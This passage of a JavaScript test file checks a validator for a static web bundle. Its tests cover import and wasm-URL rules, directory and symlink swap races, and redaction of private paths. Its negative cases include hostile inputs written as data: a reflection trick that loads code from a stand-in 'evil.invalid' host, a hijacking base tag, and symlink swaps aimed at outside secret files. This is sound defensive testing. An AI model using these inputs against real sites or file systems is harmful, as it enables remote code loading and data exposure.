        violation.code === 'ERR_DIR_CHANGED' && violation.relativePath === 'sub',
    ),
    JSON.stringify(result.violations),
  );
  assert.ok(!result.report.files.some((file) => file.relativePath.includes('outside-only')));
});

test('same-size in-place mutation during hashing is detected', (t) => {
  const rootDir = tempDir(t, 'mutate');
  const pages = join(rootDir, 'pages');
  const original = Buffer.alloc(64, 0x41);
  writeValidPages(pages, { 'payload.bin': original });
  const rootInfo = validateRoot(pages, rootDir);
  let mutated = false;
  const result = checkStaticDirectory(rootInfo, {
    hooks: {
      onBeforeFileRead: ({ relativePath }) => {
        if (relativePath === 'payload.bin' && !mutated) {
          mutated = true;
          // Same length, different bytes: without the post-read fstat
          // identity/size/mtime/ctime check a hash of either version could be
          // reported as final.
          writeFileSync(join(pages, 'payload.bin'), Buffer.alloc(64, 0x42));
        }
      },
    },
  });
  assert.equal(mutated, true);
  assert.equal(result.withinLimit, false);
  assert.ok(
    result.violations.some(
      (violation) =>
        violation.code === 'ERR_FILE_CHANGED' && violation.relativePath === 'payload.bin',
    ),
    JSON.stringify(result.violations),
  );
  const payload = result.report.files.find((file) => file.relativePath === 'payload.bin');
  assert.equal(payload.bytes, 64);
  assert.equal(payload.sha256, null);
});

test('HTML entry validation checks executable imports, not comments or strings', (t) => {
  const rootDir = tempDir(t, 'html-refs');
  const cases = [
    {
      name: 'comment-only-import',
      html: '<!-- import("./d2s_web.js") --><script type="module">await import("./not_the_glue.js");</script>',
      expect: /dynamic import\(\) specifier is not the required static glue path/,
      forbid: 'not_the_glue.js',
    },
    {
      name: 'js-comment-decoy',
      html: '<script type="module">// import("./d2s_web.js")\nawait import("./not_the_glue.js");</script>',
      expect: /ERR_HTML_JS_REF/,
      forbid: 'not_the_glue.js',
    },
    {
      name: 'string-only-decoy',
      html: '<script type="module">const s = "./d2s_web.js"; await import("./not_the_glue.js");</script>',
      expect: /ERR_HTML_JS_REF/,
      forbid: 'not_the_glue.js',
    },
    {
      name: 'no-import-at-all',
      html: '<script type="module">console.log("./d2s_web.js")</script>',
      expect: /no executable module import/,
    },
    {
      name: 'block-comment-only',
      html: '<script type="module">/* import("./d2s_web.js") */ console.log(1);</script>',
      expect: /no executable module import/,
    },
    {
      name: 'dynamic-nonliteral-import',
      html: '<script type="module">await import("./d2s_web.js"); await import(someName);</script>',
      expect: /not a static string literal/,
    },
    {
      name: 'extra-static-import',
      html: '<script type="module">import "./d2s_web.js"; import "./other_module.js";</script>',
      expect: /module script import specifier is not the required static glue path/,
      forbid: 'other_module.js',
    },
    {
      name: 'confirming-src',
      html: '<script src="./not_the_glue.js"></script>',
      expect: /not an ECMAScript module script|src is not the required static glue path/,
      forbid: 'not_the_glue.js',
    },
    {
      name: 'importmap',
      html: '<script type="importmap">{"imports":{"./d2s_web.js":"./not_the_glue.js"}}</script><script type="module">await import("./d2s_web.js");</script>',
      expect: /not an ECMAScript module script/,
      forbid: 'not_the_glue.js',
    },
    {
      name: 'unclosed-script',
      html: '<script type="module">await import("./d2s_web.js");',
      expect: /HTML did not parse cleanly|not valid ECMAScript module syntax/,
    },
    {
      name: 'style-rawtext-decoy',
      html: '<style>/* <script type="module">import("./d2s_web.js")</script> */</style>',
      expect: /no executable module import/,
    },
    {
      name: 'textarea-rcdata-decoy',
      html: '<textarea><script type="module">import("./d2s_web.js")</script></textarea>',
      expect: /no executable module import/,
    },
    {
      name: 'attribute-value-decoy',
      html: '<div data-x="<script type=\'module\'>import(\'./d2s_web.js\')</script>"></div>',
      expect: /no executable module import/,
    },
    {
      name: 'unclosed-comment-decoy',
      html: '<!-- <script type="module">import("./d2s_web.js")</script>',
      expect: /no executable module import/,
    },
    {
      name: 'slash-attribute-separator-src',
      html: '<script/src="./evil.js"></script><script type="module">import("./d2s_web.js")</script>',
      expect: /not an ECMAScript module script|src is not the required static glue path/,
      forbid: 'evil.js',
    },
    {
      name: 'template-rawtext-decoy',
      html: '<template><script type="module">import("./d2s_web.js")</script></template>',
      expect: /no executable module import/,
    },
    {
      name: 'iframe-rawtext-decoy',
      html: '<iframe><script type="module">import("./d2s_web.js")</script></iframe>',
      expect: /no executable module import/,
    },
  ];
  for (const testCase of cases) {
    const pages = join(rootDir, testCase.name);
    writeValidPages(pages, { 'index.html': Buffer.from(testCase.html) });
    const result = runCli(['--root', pages]);
    assert.equal(result.status, 1, `${testCase.name}: ${result.stdout}\n${result.stderr}`);
    assert.match(result.stderr, /\[ERR_HTML_JS_REF\] "index\.html"/, testCase.name);
    assert.match(result.stderr, testCase.expect, testCase.name);
    if (testCase.forbid !== undefined) {
      assert.ok(!result.stderr.includes(testCase.forbid), `${testCase.name}: offending literal must not be echoed`);
    }
  }
});

test('pinned tracked index.html is accepted as the positive HTML entry control', (t) => {
  const rootDir = tempDir(t, 'pinned-html');
  const pages = join(rootDir, 'pages');
  writeValidPages(pages, {
    'index.html': readFileSync(join(REPO_ROOT, 'apps', 'd2s-web', 'web', 'index.html')),
  });
  const reportPath = join(rootDir, 'pinned-html-report.json');
  const result = runCli(['--root', pages, '--json', reportPath]);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(readFileSync(reportPath, 'utf8'));
  assert.equal(report.withinLimit, true);
  assert.equal(report.violations.length, 0);
});

test('JS wasm reference must resolve to the required root module, not a subdir or decoy', (t) => {
  const rootDir = tempDir(t, 'js-refs');
  const cases = [
    {
      name: 'subdir',
      js: 'const u = new URL("sub/d2s_web_bg.wasm", import.meta.url);\n',
      expect: /does not resolve to the required root module/,
      forbid: 'sub/d2s_web_bg.wasm',
    },
    {
      name: 'decoy-only',
      js: 'const u = new URL("decoy_bg.wasm", import.meta.url);\n',
      expect: /does not resolve to the required root module/,
      forbid: 'decoy_bg.wasm',
    },
    {
      name: 'required-and-decoy',
      js: 'const a = new URL("d2s_web_bg.wasm", import.meta.url);\nconst b = new URL("decoy_bg.wasm", import.meta.url);\n',
      expect: /does not resolve to the required root module/,
      forbid: 'decoy_bg.wasm',
    },
    {
      name: 'query-string',
      js: 'const u = new URL("d2s_web_bg.wasm?v=1", import.meta.url);\n',
      expect: /does not resolve to the required root module/,
      forbid: '?v=1',
    },
    {
      name: 'parent-traversal',
      js: 'const u = new URL("../d2s_web_bg.wasm", import.meta.url);\n',
      expect: /does not resolve to the required root module/,
      forbid: '../d2s_web_bg.wasm',
    },
    {
      name: 'other-base',
      js: 'const u = new URL("d2s_web_bg.wasm", location.href);\n',
      expect: /not resolved against import\.meta\.url/,
    },
    {
      name: 'unrelated-string-only',
      js: 'console.log("d2s_web_bg.wasm");\n',
      expect: /no executable new URL/,
    },
    {
      name: 'same-size-decoy-string',
      js: 'const u = new URL("d2s_web_bg.wasm", import.meta.url); const extra = "decoy_bg.wasm";\n',
      expect: /does not resolve to the required root module/,
      forbid: 'decoy_bg.wasm',
    },
    {
      name: 'dynamic-template-with-good-url',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url);\nconst bad = new URL(`d2s_web_bg.wasm${suffix}`, import.meta.url);\n',
      expect: /not a static string literal|dynamic template literal/,
      forbid: '${suffix}',
    },
    {
      name: 'dynamic-template-only',
      js: 'const bad = new URL(`d2s_web_bg.wasm${suffix}`, import.meta.url);\n',
      expect: /not a static string literal|dynamic template literal/,
      forbid: '${suffix}',
    },
    {
      name: 'dynamic-template-prefix',
      js: 'const bad = new URL(`${prefix}.wasm`, import.meta.url);\n',
      expect: /not a static string literal|dynamic template literal/,
      forbid: '${prefix}',
    },
    {
      name: 'nonliteral-url-arg-with-good',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url);\nconst bad = new URL(wasmName, import.meta.url);\n',
      expect: /not a static string literal/,
      forbid: 'wasmName',
    },
    {
      name: 'nonliteral-url-arg-alone',
      js: 'const bad = new URL(wasmSpecifier, import.meta.url);\n',
      expect: /not a static string literal/,
      forbid: 'wasmSpecifier',
    },
    {
      name: 'concat-subdir-with-good',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url);\nconst bad = new URL("sub/decoy." + "wasm", import.meta.url);\n',
      expect: /not a static string literal/,
      forbid: 'sub/decoy',
    },
    {
      name: 'concat-root-escaping-suffix-with-good',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url);\nconst bad = new URL("d2s_web_bg.wasm" + suffix, import.meta.url);\n',
      expect: /not a static string literal|dynamic string concatenation/,
      forbid: 'suffix',
    },
    {
      name: 'concat-static-root-with-good',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url);\nconst bad = new URL("d2s_web." + "wasm", import.meta.url);\n',
      expect: /not a static string literal/,
      forbid: 'd2s_web." +',
    },
    {
      name: 'extra-argument-with-good',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url);\nconst bad = new URL("d2s_web_bg.wasm", import.meta.url, extra);\n',
      expect: /does not have the exact/,
    },
    {
      name: 'wrong-base-with-good',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url);\nconst bad = new URL("d2s_web_bg.wasm", window.location.href);\n',
      expect: /not resolved against import\.meta\.url/,
    },
    {
      name: 'concat-wasm-outside-url',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url);\nconst s = "sub/decoy." + "wasm";\n',
      expect: /dynamic string concatenation|does not resolve to the required root module/,
      forbid: 'sub/decoy',
    },
    {
      name: 'dynamic-template-outside-url-with-good',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url);\nconst s = `sub/decoy.wasm${tail}`;\n',
      expect: /dynamic template literal/,
      forbid: 'sub/decoy',
    },
    {
      name: 'absolute-synthetic-origin-wasm-url',
      js: 'const u = new URL("https://d2s.invalid/d2s_web_bg.wasm", import.meta.url);\n',
      expect: /does not resolve to the required root module/,
      forbid: 'https://d2s.invalid',
    },
    {
      name: 'network-path-wasm-url',
      js: 'const u = new URL("//d2s.invalid/d2s_web_bg.wasm", import.meta.url);\n',
      expect: /does not resolve to the required root module/,
      forbid: 'd2s.invalid',
    },
    {
      name: 'absolute-world-obvious-wasm-url',
      js: 'const u = new URL("https://cdn.example.com/d2s_web_bg.wasm", import.meta.url);\n',
      expect: /does not resolve to the required root module/,
      forbid: 'cdn.example.com',
    },
    {
      name: 'absolute-alternate-path-with-sibling-name',
      js: 'const u = new URL("https://d2s.invalid/assets/d2s_web_bg.wasm", import.meta.url);\n',
      expect: /does not resolve to the required root module/,
      forbid: 'assets/',
    },
    {
      name: 'absolute-url-with-good-call',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url); const bad = new URL("https://d2s.invalid/d2s_web_bg.wasm", import.meta.url);\n',
      expect: /does not resolve to the required root module/,
      forbid: 'https://d2s.invalid',
    },
    {
      name: 'computed-double-constructor-bypass',
      js: `const run = ({})["constructor"]["constructor"]('return import("https://evil.invalid/x.js")'); run(); const good = new URL("d2s_web_bg.wasm", import.meta.url);`,
      expect: /dynamic-evaluation or reflection-named member property/,
      forbid: 'constructor',
    },
    {
      name: 'dot-constructor-bypass',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url); const run = ({}).constructor;',
      expect: /dynamic-evaluation or reflection-named member property|dynamic code evaluation/,
      forbid: 'constructor',
    },
    {
      name: 'template-constructor-property',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url); const run = ({})[`constructor`];',
      expect: /dynamic-evaluation or reflection-named member property/,
      forbid: 'constructor',
    },
    {
      name: 'concat-constructor-property',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url); const run = ({})["con" + "structor"];',
      expect: /dynamic-evaluation or reflection-named member property/,
      forbid: 'con',
    },
    {
      name: 'bound-const-constructor-property',
      js: 'const c = "constructor"; const run = ({})[c]; const good = new URL("d2s_web_bg.wasm", import.meta.url);',
      expect: /dynamic-evaluation or reflection-named member property/,
      forbid: 'constructor',
    },
    {
      name: 'function-property-bypass',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url); const f = ({})["Function"];',
      expect: /dynamic-evaluation or reflection-named member property/,
      forbid: 'Function',
    },
  ];
  for (const testCase of cases) {
    const pages = join(rootDir, testCase.name);
    writeValidPages(pages, { 'd2s_web.js': Buffer.from(testCase.js) });
    const result = runCli(['--root', pages]);
    assert.equal(result.status, 1, `${testCase.name}: ${result.stdout}\n${result.stderr}`);
    assert.match(result.stderr, /\[ERR_JS_(?:WASM_REF|MODULE_SHAPE)\] "d2s_web\.js"/, testCase.name);
    assert.match(result.stderr, testCase.expect, testCase.name);
    if (testCase.forbid !== undefined) {
      assert.ok(!result.stderr.includes(testCase.forbid), `${testCase.name}: offending literal must not be echoed`);
    }
  }

  // Positive controls: generated-style reference and a comment-only decoy.
  const positiveCases = {
    'comment-decoy-with-valid-url':
      '// new URL("decoy_bg.wasm", import.meta.url)\nconst u = new URL("d2s_web_bg.wasm", import.meta.url);\n',
    'dot-slash-valid': 'const u = new URL("./d2s_web_bg.wasm", import.meta.url);\n',
    'root-slash-valid': 'const u = new URL("/d2s_web_bg.wasm", import.meta.url);\n',
  };
  for (const [name, js] of Object.entries(positiveCases)) {
    const pages = join(rootDir, name);
    writeValidPages(pages, { 'd2s_web.js': Buffer.from(js) });
    const result = runCli(['--root', pages]);
    assert.equal(result.status, 0, `${name}: ${result.stdout}\n${result.stderr}`);
  }
});

test('generated real d2s_web.js from a valid build passes the JS entry control', (t) => {
  // Real generated glue may not be present in a clean checkout; when it is
  // available in ignored build output, validate it without touching it.
  const candidates = [
    join(REPO_ROOT, 'artifacts', 'pages', 'd2s_web.js'),
    join(REPO_ROOT, 'artifacts', 'web', 'd2s_web.js'),
  ];
  const realJs = candidates.find((candidate) => existsSync(candidate));
  if (realJs === undefined) {
    t.skip('ignored generated d2s_web.js is not present in this checkout');
    return;
  }
  const rootDir = tempDir(t, 'real-glue');
  const pages = join(rootDir, 'pages');
  writeValidPages(pages, { 'd2s_web.js': readFileSync(realJs) });
  const result = runCli(['--root', pages]);
  assert.equal(result.status, 0, `${result.stdout}\n${result.stderr}`);
});


test('nested real-directory replacement during onAfterReadDirectory is rejected without scanning outside', (t) => {
  const rootDir = tempDir(t, 'nested-real-swap');
  const pages = join(rootDir, 'pages');
  const outside = join(rootDir, 'outside');
  writeValidPages(pages, { 'sub/keep.bin': Buffer.from('keep') });
  mkdirSync(outside);
  writeFileSync(join(outside, 'outside-only.txt'), Buffer.from('outside-only-content'));
  const rootInfo = validateRoot(pages, rootDir);
  let swapped = false;
  const result = checkStaticDirectory(rootInfo, {
    hooks: {
      onAfterReadDirectory: ({ relativePath }) => {
        if (relativePath === '.' && !swapped) {
          swapped = true;
          renameSync(join(pages, 'sub'), join(rootDir, 'original-sub'));
          renameSync(outside, join(pages, 'sub'));
        }
      },
    },
  });
  assert.equal(swapped, true);
  assert.equal(result.withinLimit, false);
  assert.equal(result.report.withinLimit, false);
  assert.ok(
    result.violations.some(
      (violation) => violation.code === 'ERR_DIR_CHANGED' && violation.relativePath === 'sub',
    ),
    JSON.stringify(result.violations),
  );
  assert.ok(!result.report.files.some((file) => file.relativePath.includes('outside-only')));
  assert.ok(!result.report.files.some((file) => file.relativePath.startsWith('sub/')));
});

test('nested directory content swap before its own readdir hook is rejected', (t) => {
  const rootDir = tempDir(t, 'nested-before-readdir-swap');
  const pages = join(rootDir, 'pages');
  const outside = join(rootDir, 'outside');
  writeValidPages(pages, { 'sub/keep.bin': Buffer.from('keep') });
  mkdirSync(outside);
  writeFileSync(join(outside, 'outside-only.txt'), Buffer.from('outside-only-content'));
  const rootInfo = validateRoot(pages, rootDir);
  let swapped = false;
  const result = checkStaticDirectory(rootInfo, {
    hooks: {
      onBeforeReadDirectory: ({ relativePath }) => {
        if (relativePath === 'sub' && !swapped) {
          swapped = true;
          renameSync(join(pages, 'sub'), join(rootDir, 'original-sub'));
          renameSync(outside, join(pages, 'sub'));
        }
      },
    },
  });
  assert.equal(swapped, true);
  assert.equal(result.withinLimit, false);
  assert.ok(
    result.violations.some(
      (violation) => violation.code === 'ERR_DIR_CHANGED' && violation.relativePath === 'sub',
    ),
    JSON.stringify(result.violations),
  );
  assert.ok(!result.report.files.some((file) => file.relativePath.includes('outside-only')));
});


test('HTML rawtext/attribute/comment decoys are ignored while a real executable import still passes', (t) => {
  const rootDir = tempDir(t, 'html-decoys-positive');
  const pages = join(rootDir, 'pages');
  const html = [
    '<!-- <script type="module">import("./d2s_web.js")</script> -->',
    '<style>/* <script type="module">import("./d2s_web.js")</script> */</style>',
    '<textarea><script type="module">import("./d2s_web.js")</script></textarea>',
    '<div data-x="<script type=\'module\'>import(\'./d2s_web.js\')</script>"></div>',
    '<template><script type="module">import("./not_the_glue.js")</script></template>',
    '<iframe><script>import("./not_the_glue.js")</script></iframe>',
    '<script type="module">await import("./d2s_web.js");</script>',
  ].join('\n');
  writeValidPages(pages, { 'index.html': Buffer.from(html) });
  const result = runCli(['--root', pages]);
  assert.equal(result.status, 0, `${result.stdout}\n${result.stderr}`);
});

test('onAfterFileRead root symlink replacement never reads or reports outside secret hashes', (t) => {
  const rootDir = tempDir(t, 'after-read-root-swap');
  const pages = join(rootDir, 'pages');
  const outside = join(rootDir, 'outside');
  writeValidPages(pages, {
    'a.bin': Buffer.from('inside-a'),
    'b.bin': Buffer.from('inside-b'),
  });
  writeValidPages(outside, {
    'b.bin': Buffer.from('OUTSIDE-SECRET-BYTES'),
    'outside-only.txt': Buffer.from('OUTSIDE-ONLY'),
  });
  const outsideSecretSha = sha256(Buffer.from('OUTSIDE-SECRET-BYTES'));
  const rootInfo = validateRoot(pages, rootDir);
  const original = join(rootDir, 'original-pages');
  let swapped = false;
  const result = checkStaticDirectory(rootInfo, {
    hooks: {
      onAfterFileRead: ({ relativePath }) => {
        if (relativePath === 'a.bin' && !swapped) {
          swapped = true;
          renameSync(pages, original);
          symlinkSync(outside, pages);
        }
      },
    },
  });
  assert.equal(swapped, true);
  assert.equal(result.withinLimit, false);
  assert.ok(result.violations.some((v) => v.code === 'ERR_ROOT_CHANGED'), JSON.stringify(result.violations));
  assert.ok(!result.report.files.some((f) => f.relativePath === 'b.bin'));
  const serialized = JSON.stringify(result.report);
  assert.ok(!serialized.includes(outsideSecretSha), 'outside secret sha must never appear in report');
  assert.ok(!serialized.includes('OUTSIDE-SECRET-BYTES'));
  // The already-read inside file must not report a hash after the detected swap.
  const aEntry = result.report.files.find((f) => f.relativePath === 'a.bin');
  assert.ok(aEntry === undefined || aEntry.sha256 === null);
});

test('onAfterFileRead nested directory replacement never reads or reports outside secret hashes', (t) => {
  const rootDir = tempDir(t, 'after-read-nested-swap');
  const pages = join(rootDir, 'pages');
  const outside = join(rootDir, 'outside');
  writeValidPages(pages, {
    'sub/a.bin': Buffer.from('inside-a'),
    'sub/b.bin': Buffer.from('inside-b'),
  });
  mkdirSync(outside);
  writeFileSync(join(outside, 'b.bin'), Buffer.from('OUTSIDE-NESTED-SECRET'));
  const outsideSecretSha = sha256(Buffer.from('OUTSIDE-NESTED-SECRET'));
  const rootInfo = validateRoot(pages, rootDir);
  let swapped = false;
  const result = checkStaticDirectory(rootInfo, {
    hooks: {
      onAfterFileRead: ({ relativePath }) => {
        if (relativePath === 'sub/a.bin' && !swapped) {
          swapped = true;
          renameSync(join(pages, 'sub'), join(rootDir, 'original-sub'));
          symlinkSync(outside, join(pages, 'sub'));
        }
      },
    },
  });
  assert.equal(swapped, true);
  assert.equal(result.withinLimit, false);
  assert.ok(
    result.violations.some((v) => v.code === 'ERR_DIR_CHANGED' || v.code === 'ERR_ROOT_CHANGED'),
    JSON.stringify(result.violations),
  );
  const serialized = JSON.stringify(result.report);
  assert.ok(!serialized.includes(outsideSecretSha));
  assert.ok(!serialized.includes('OUTSIDE-NESTED-SECRET'));
  assert.ok(!result.report.files.some((f) => f.relativePath === 'sub/b.bin'));
});

test('validateRoot detects pathname swap between initial lstat and realpath resolution', (t) => {
  const rootDir = tempDir(t, 'validate-root-race');
  const pages = join(rootDir, 'pages');
  const outside = join(rootDir, 'outside');
  writeValidPages(pages);
  writeValidPages(outside, { 'outside-only.txt': Buffer.from('outside') });
  let swapped = false;
  assert.throws(
    () =>
      validateRoot(pages, rootDir, {
        afterInitialLstat: () => {
          swapped = true;
          renameSync(pages, join(rootDir, 'original-pages'));
          symlinkSync(outside, pages);
        },
      }),
    /ERR_ROOT_CHANGED|root identity changed/,
  );
  assert.equal(swapped, true);
});

test('validateRoot detects real-directory replacement after realpath resolution', (t) => {
  const rootDir = tempDir(t, 'validate-root-race-real');
  const pages = join(rootDir, 'pages');
  const outside = join(rootDir, 'outside');
  writeValidPages(pages);
  writeValidPages(outside, { 'outside-only.txt': Buffer.from('outside') });
  let swapped = false;
  assert.throws(
    () =>
      validateRoot(pages, rootDir, {
        afterRealpath: () => {
          swapped = true;
          renameSync(pages, join(rootDir, 'original-pages'));
          renameSync(outside, pages);
        },
      }),
    /ERR_ROOT_CHANGED|opened root identity does not match/,
  );
  assert.equal(swapped, true);
});


test('unsupported Python/dir_fd platform fails typed with no path-based fallback', (t) => {
  const rootDir = tempDir(t, 'platform-preflight');
  const pages = join(rootDir, 'pages');
  writeValidPages(pages);
  const result = runCli(['--root', pages], { env: { ...process.env, D2S_PYTHON: '/bin/false' } });
  assert.equal(result.status, 2);
  assert.match(result.stderr, /\[ERR_PLATFORM\]/);
  assert.ok(!result.stderr.includes('descriptor-relative'));
});

// ---------------------------------------------------------------------------
// Kimi 7 + DeepSeek additional regression cases (maintained parsers, dir_fd).
// ---------------------------------------------------------------------------

import { DirFdBroker, validateBrokerResponse } from './fsdirfd.mjs';
import { writeJsonReport } from './check-size.mjs';

test('standalone writeJsonReport pins parent dir_fd and rejects parent replacement without outside writes', (t) => {
  const base = tempDir(t, 'report-parent-pin');
  const parent = join(base, 'reports');
  const moved = join(base, 'reports-moved');
  const outside = join(base, 'outside');
  mkdirSync(parent);
  mkdirSync(outside);
  const rootDir = join(base, 'root');
  writeValidPages(rootDir);
  let swapped = false;
  assert.throws(
    () =>
      writeJsonReport('./report.json', parent, rootDir, { withinLimit: false, files: [] }, {
        hooks: {
          afterParentOpened: () => {
            swapped = true;
            renameSync(parent, moved);
            symlinkSync(outside, parent);
          },
        },
      }),
    /ERR_JSON_PATH|parent directory path identity changed/,
  );
  assert.equal(swapped, true);
  assert.deepEqual(readdirSync(outside), []);
  assert.equal(existsSync(join(moved, 'report.json')), false);
  assert.equal(lstatSync(parent).isSymbolicLink(), true);
});

test('HTML5 comment --!>, raw end tags, classic scripts, base, long bindings and template substitutions are validated', (t) => {
  const rootDir = tempDir(t, 'html-parser-cases');
  const badCases = [
    {
      name: 'comment-bang-end-bad-script',
      html: '<!-- --!><script type="module">import("./bad_script.js")</script>',
      expect: /dynamic import\(\) specifier is not the required static glue path/,
      forbid: 'bad_script.js',
    },
    {
      name: 'comment-bang-end-good-script',
      html: '<!-- --!><script type="module">import("./d2s_web.js")</script><!-- -->',
      expect: null,
    },
    {
      name: 'raw-endtag-attr',
      html: '<script type="module">import("./bad_raw.js");</script foo="\\"><!--\\">',
      expect: /ERR_HTML_JS_REF/,
      forbid: 'bad_raw.js',
    },
    {
      name: 'default-classic-script',
      html: '<script>import "./d2s_web.js";</script>',
      expect: /not an ECMAScript module script/,
    },
    {
      name: 'text-javascript-src',
      html: '<script type="text/javascript" src="./d2s_web.js"></script>',
      expect: /not an ECMAScript module script/,
    },
    {
      name: 'nomodule-src',
      html: '<script type="module" nomodule src="./d2s_web.js"></script>',
      expect: /nomodule/,
    },
    {
      name: 'nbsp-type',
      html: '<script type="\u00a0text/javascript" src="./d2s_web.js"></script>',
      expect: /not an ECMAScript module script/,
    },
    {
      name: 'base-element',
      html: '<base href="https://evil.invalid/"><script type="module">import("./d2s_web.js")</script>',
      expect: /base element is not allowed/,
    },
    {
      name: 'template-url-substitution',
      html: '<script type="module">const x = `${new URL("decoy_bg.wasm", import.meta.url)}`; import("./d2s_web.js");</script>',
      expect: /does not resolve to the required root module/,
      forbid: 'decoy_bg.wasm',
    },
    {
      name: 'template-nonliteral-url-substitution',
      html: '<script type="module">const x = `${new URL(evilVar, import.meta.url)}`; import("./d2s_web.js");</script>',
      expect: /not a static string literal/,
    },
    {
      name: 'template-import-substitution',
      html: '<script type="module">const x = `${import("./bad_sub.js")}`; import("./d2s_web.js");</script>',
      expect: /dynamic import\(\) specifier is not the required static glue path/,
      forbid: 'bad_sub.js',
    },
    {
      name: 'template-await-import-substitution',
      html: '<script type="module">const x = `${await import("./bad_await.js")}`; import("./d2s_web.js");</script>',
      expect: /dynamic import\(\) specifier is not the required static glue path/,
      forbid: 'bad_await.js',
    },
    {
      name: 'long-binding-decoy-import',
      html: `<script type="module">import { ${Array.from({ length: 260 }, (_, i) => `b${i}`).join(', ')} } from "./d2s_web.js"; import { x } from "./bad_long.js";</script>`,
      expect: /module script import specifier is not the required static glue path/,
      forbid: 'bad_long.js',
    },
    {
      name: 'inline-syntax-error',
      html: '<script type="module">const = ;</script>',
      expect: /not valid ECMAScript module syntax/,
    },
    {
      name: 'inline-absolute-synthetic-wasm-url',
      html: '<script type="module">import("./d2s_web.js"); const u = new URL("https://d2s.invalid/d2s_web_bg.wasm", import.meta.url);</script>',
      expect: /does not resolve to the required root module/,
      forbid: 'https://d2s.invalid',
    },
    {
      name: 'inline-constructor-bypass',
      html: `<script type="module">import("./d2s_web.js"); const run = ({})["constructor"]["constructor"]('return import("https://evil.invalid/x.js")');</script>`,
      expect: /dynamic-evaluation or reflection-named member property/,
      forbid: 'constructor',
    },
  ];
  for (const testCase of badCases) {
    const pages = join(rootDir, testCase.name);
    writeValidPages(pages, { 'index.html': Buffer.from(testCase.html) });
    const result = runCli(['--root', pages]);
    if (testCase.expect === null) {
      assert.equal(result.status, 0, `${testCase.name}: ${result.stdout}\\n${result.stderr}`);
      continue;
    }
    assert.equal(result.status, 1, `${testCase.name}: ${result.stdout}\\n${result.stderr}`);
    assert.match(result.stderr, /\[ERR_HTML_JS_REF\] "index\.html"/, testCase.name);
    assert.match(result.stderr, testCase.expect, testCase.name);
    if (testCase.forbid !== undefined) {
      assert.ok(!result.stderr.includes(testCase.forbid), `${testCase.name}: offending literal must not be echoed`);
    }
  }

  // Positive: a real module import alongside template substitutions that have
  // no dependency/URL/dynamic-code content is accepted.
  const okPages = join(rootDir, 'good-template');
  writeValidPages(okPages, {
    'index.html': Buffer.from('<script type="module">const a = `value=${1 + 2}`; import("./d2s_web.js");</script>'),
  });
  const okResult = runCli(['--root', okPages]);
  assert.equal(okResult.status, 0, `${okResult.stdout}\\n${okResult.stderr}`);
});

test('ECMAScript AST rejects template substitutions, computed URL, aliases, division and split wasm fragments', (t) => {
  const rootDir = tempDir(t, 'js-parser-cases');
  const cases = [
    {
      name: 'template-new-url-substitution',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url); const x = `${new URL("decoy_bg.wasm", import.meta.url)}`;',
      expect: /does not resolve to the required root module/,
      forbid: 'decoy_bg.wasm',
    },
    {
      name: 'template-nonliteral-new-url',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url); const x = `${new URL(evilVar, import.meta.url)}`;',
      expect: /not a static string literal/,
    },
    {
      name: 'division-regex-url',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url); x++ / new URL("decoy_bg.wasm", import.meta.url)/y;',
      expect: /does not resolve to the required root module/,
      forbid: 'decoy_bg.wasm',
    },
    {
      name: 'computed-global-url-alias',
      js: 'const U = globalThis["URL"]; const u = new U("d2s_web_bg.wasm", import.meta.url);',
      expect: /computed member access on a global object|URL-named member/,
    },
    {
      name: 'computed-new-global-url',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url); const u = new globalThis["URL"]("d2s_web_bg.wasm", import.meta.url);',
      expect: /URL-named member callee|computed member access/,
    },
    {
      name: 'split-literal-variable',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url); const x = "evil.wa" + variable;',
      expect: /dynamic string concatenation/,
      forbid: 'evil.wa',
    },
    {
      name: 'template-static-substitution-wasm',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url); const x = `evil.wa${"sm"}`;',
      expect: /wasm specifier does not resolve|dynamic template literal/,
      forbid: 'evil.wa',
    },
    {
      name: 'syntax-error',
      js: 'const = ;',
      expect: /ERR_JS_SYNTAX|not valid ECMAScript module syntax/,
    },
    {
      name: 'glue-static-import-decoy',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url); import "./bad_glue.js";',
      expect: /module import|not the required static glue path|pinned static bundle shape/,
      forbid: 'bad_glue.js',
    },
  ];
  for (const testCase of cases) {
    const pages = join(rootDir, testCase.name);
    writeValidPages(pages, { 'd2s_web.js': Buffer.from(testCase.js) });
    const result = runCli(['--root', pages]);
    assert.equal(result.status, 1, `${testCase.name}: ${result.stdout}\\n${result.stderr}`);
    assert.match(result.stderr, /\[ERR_JS_(?:WASM_REF|MODULE_SHAPE|SYNTAX)\] "d2s_web\.js"/, testCase.name);
    assert.match(result.stderr, testCase.expect, testCase.name);
    if (testCase.forbid !== undefined) {
      assert.ok(!result.stderr.includes(testCase.forbid), `${testCase.name}: offending literal must not be echoed`);
    }
  }
});

test('diagnostics and JSON report do not echo offending private paths or specifiers', (t) => {
  const rootDir = tempDir(t, 'redaction');
  const pages = join(rootDir, 'pages');
  const reportPath = join(rootDir, 'redaction-report.json');
  writeValidPages(pages, {
    'd2s_web.js': Buffer.from(
      'const good = new URL("d2s_web_bg.wasm", import.meta.url); const bad = new URL("/Users/smurf/private-pack-secret/decoy.wasm", import.meta.url);',
    ),
  });
  const result = runCli(['--root', pages, '--json', reportPath]);
  assert.equal(result.status, 1);
  const reportText = readFileSync(reportPath, 'utf8');
  for (const text of [result.stdout, result.stderr, reportText]) {
    assert.ok(!text.includes('/Users/smurf'), 'absolute private path must not be echoed');
